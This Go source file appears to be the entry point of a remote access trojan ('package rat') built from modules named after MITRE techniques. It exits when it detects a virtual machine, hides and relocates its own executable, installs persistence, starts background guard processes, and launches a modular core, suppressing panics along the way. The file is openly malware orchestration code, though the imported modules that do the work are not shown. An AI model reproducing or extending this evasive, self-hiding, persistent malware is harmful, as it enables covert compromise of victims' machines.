package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/dependencies"
	"Billy/agent/internal/modcore"
	"context"
	"fmt"
	"log/slog"
	"os"
	"path/filepath"
)

func Run() {
	if !virtualization.New().Check() {
		os.Exit(0)
	}

	if !persistence.New().CheckExists() {
		selfInstalling()
		os.Exit(0)
	}

	defer func() {
		if r := recover(); r != nil {
		}
	}()

	deps, _ := dependencies.NewDependencies()

	defer deps.Close()

	guardprocesses.New().BackgroundTasks()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	modCoreService := modcore.New(deps)

	slog.Info("Starting ModCore subsystem...")
	if err := modCoreService.Start(ctx); err != nil {
		fmt.Printf("Critical error in ModCore: %s", err.Error())
		os.WriteFile(filepath.Join(os.Getenv("TEMP"), "e.txt"), []byte(err.Error()), 0644)
		slog.Error(fmt.Sprintf("Critical error in ModCore: %v", err))
	}
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}
